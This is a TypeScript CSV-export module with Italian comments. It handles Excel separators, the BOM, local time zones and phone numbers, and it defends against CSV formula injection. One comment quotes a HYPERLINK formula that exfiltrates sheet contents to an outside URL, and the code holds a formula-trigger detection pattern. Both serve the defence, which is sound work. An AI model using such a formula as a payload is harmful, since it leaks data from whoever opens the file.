type CsvColumn<TRow> = {
    header: string;
    value: (row: TRow) => string | number | boolean | Date | null | undefined;
    /**
     * Il valore è un codice o un numero di telefono, non una quantità: Excel deve leggerlo come
     * testo. Vedi `toTextCell`.
     */
    asText?: boolean;
};

type CsvOptions = {
    /**
     * Il fuso in cui scrivere le date-ora (`Date`). Senza, restano l'istante in UTC in formato
     * ISO. Con il fuso del laboratorio escono come `2026-09-22 00:30`, che Excel legge come data.
     */
    timeZone?: string;
};

/**
 * Punto e virgola, non la virgola dello standard: il file lo apre Excel con un doppio clic, e
 * Excel divide le colonne con il "separatore di elenco" delle impostazioni internazionali di
 * Windows, che in italiano è `;` (la virgola lì separa i decimali). Con la virgola ogni riga
 * finiva intera nella colonna A. LibreOffice e Google Fogli il separatore lo chiedono o lo
 * riconoscono all'importazione, quindi non ci perdono.
 */
const separator = ";";

// RFC 4180: un campo va tra virgolette solo se contiene il separatore, virgolette o un
// a-capo, e le virgolette al suo interno si raddoppiano. Tutto il resto esce così com'è.
const escapeCsvField = (raw: string): string => (/[";\r\n]/.test(raw) ? `"${raw.replace(/"/g, '""')}"` : raw);

/**
 * Excel e LibreOffice trattano come formula ogni cella che comincia con `=`, `+`, `-` o `@`
 * (e con tab o a-capo, che alcune versioni scartano prima di guardare il primo carattere), e
 * le virgolette RFC 4180 non lo impediscono: vengono tolte prima della valutazione. I testi
 * esportati li scrive chiunque abbia un account (note, nomi, descrizioni), mentre il file lo
 * apre di solito l'amministratore: una nota come `=HYPERLINK("https://…?d="&B2;"apri")`
 * spediva altrove il contenuto del foglio. Anche senza cattive intenzioni un telefono scritto
 * `+39 333 …` diventava una formula sbagliata al posto del numero.
 *
 * L'apostrofo davanti è la difesa raccomandata da OWASP: il foglio mostra il testo così
 * com'è, apostrofo compreso. Un numero scritto come testo (i prezzi `numeric` arrivano da
 * Postgres come stringhe, anche negativi) non è una formula e resta intatto, altrimenti
 * `-5.00` non sarebbe più sommabile.
 */
const formulaTriggerPattern = /^[=+\-@\t\r]/;
const plainNumberPattern = /^[+-]?\d+(?:\.\d+)?$/;

const neutralizeFormula = (text: string): string =>
    formulaTriggerPattern.test(text) && !plainNumberPattern.test(text) ? `'${text}` : text;

/**
 * Un telefono `0612345678` in una cella CSV diventa per Excel il numero 612345678 (lo zero
 * sparisce) e con la colonna stretta un cellulare si legge `3,33E+09`. Il CSV non ha un modo per
 * dire "questo è testo": l'unico che Excel, LibreOffice e Fogli Google rispettano tutti è la
 * formula costante `="0612345678"`, che vale il testo scritto tra le virgolette.
 *
 * È una formula, quindi vale solo per ciò che non può contenere altro: cifre, spazi, `+`, `-`,
 * parentesi e punti, mai virgolette né `=` interni. Tutto il resto passa dalla difesa
 * ordinaria di `neutralizeFormula`, che una formula vera la disarma.
 */
const phoneLikePattern = /^[\d\s+().-]+$/;

const toTextCell = (text: string): string => (phoneLikePattern.test(text) ? `="${text}"` : neutralizeFormula(text));

const dateTimeFormatters = new Map<string, Intl.DateTimeFormat>();

const getDateTimeFormatter = (timeZone: string) => {
    let formatter = dateTimeFormatters.get(timeZone);

    if (!formatter) {
        formatter = new Intl.DateTimeFormat("en-CA", {
            timeZone,
            year: "numeric",
            month: "2-digit",
            day: "2-digit",
            hour: "2-digit",
            minute: "2-digit",
            hourCycle: "h23",
        });
        dateTimeFormatters.set(timeZone, formatter);
    }

    return formatter;
};

const quarterHourMs = 15 * 60 * 1000;
const offsetCache = new Map<string, number>();

/**
 * Lo scarto del fuso dall'UTC, in millisecondi, per l'istante dato.
 *
 * `formatToParts` costa circa 100 µs a chiamata: su un export di 20.000 clienti erano quasi due
 * secondi in cui il server non rispondeva a nessuno (stress test del 2026-12-16). Lo scarto però
 * cambia di rado, e sempre su un quarto d'ora UTC (anche nei fusi da :30 e :45), quindi si
 * calcola una volta per quarto d'ora e il resto è aritmetica. La cache vale per un solo export
 * (`toCsv` la svuota): al più una voce per quarto d'ora distinto delle sue date.
 */
const timeZoneOffsetMs = (instantMs: number, timeZone: string): number => {
    const bucketStart = Math.floor(instantMs / quarterHourMs) * quarterHourMs;
    const key = `${timeZone}|${bucketStart}`;
    const cached = offsetCache.get(key);

    if (cached !== undefined) {
        return cached;
    }

    const parts = Object.fromEntries(
        getDateTimeFormatter(timeZone)
            .formatToParts(new Date(bucketStart))
            .map((part) => [part.type, part.value])
    );
    const localAsUtc = Date.UTC(
        Number(parts.year),
        Number(parts.month) - 1,
        Number(parts.day),
        Number(parts.hour),
        Number(parts.minute)
    );
    const offset = localAsUtc - bucketStart;
    offsetCache.set(key, offset);

    return offset;
};

const twoDigits = (value: number) => String(value).padStart(2, "0");

/** `2026-09-22 00:30` nel fuso dato: la data e l'ora che vede chi lavora nel laboratorio. */
const formatLocalDateTime = (value: Date, timeZone: string): string => {
    const local = new Date(value.getTime() + timeZoneOffsetMs(value.getTime(), timeZone));

    return (
        `${local.getUTCFullYear()}-${twoDigits(local.getUTCMonth() + 1)}-${twoDigits(local.getUTCDate())} ` +
        `${twoDigits(local.getUTCHours())}:${twoDigits(local.getUTCMinutes())}`
    );
};

const toCsvText = (
    value: string | number | boolean | Date | null | undefined,
    { asText, timeZone }: { asText?: boolean; timeZone?: string }
): string => {
    if (value == null) {
        return "";
    }

    if (value instanceof Date) {
        return timeZone ? formatLocalDateTime(value, timeZone) : value.toISOString();
    }

    if (typeof value === "boolean") {
        return value ? "Sì" : "No";
    }

    if (typeof value === "string") {
        return asText ? toTextCell(value) : neutralizeFormula(value);
    }

    return String(value);
};

/**
 * Il BOM UTF-8 in testa: senza, Excel su Windows (il caso d'uso qui, un laboratorio con
 * dati in italiano) apre il file assumendo la codifica del sistema e mostra gli accenti
 * come sequenze illeggibili. `\r\n` per lo stesso motivo, è quello che Excel si aspetta.
 */
const byteOrderMark = String.fromCharCode(0xfeff);

export const toCsv = <TRow>(rows: TRow[], columns: CsvColumn<TRow>[], options: CsvOptions = {}): string => {
    // Gli scarti del fuso valgono per questo file: tenerli fra un export e l'altro farebbe crescere
    // la cache per tutta la vita del processo.
    offsetCache.clear();
    const lines = [
        columns.map((column) => escapeCsvField(column.header)),
        ...rows.map((row) =>
            columns.map((column) =>
                escapeCsvField(toCsvText(column.value(row), { asText: column.asText, timeZone: options.timeZone }))
            )
        ),
    ];

    return `${byteOrderMark}${lines.map((line) => line.join(separator)).join("\r\n")}\r\n`;
};
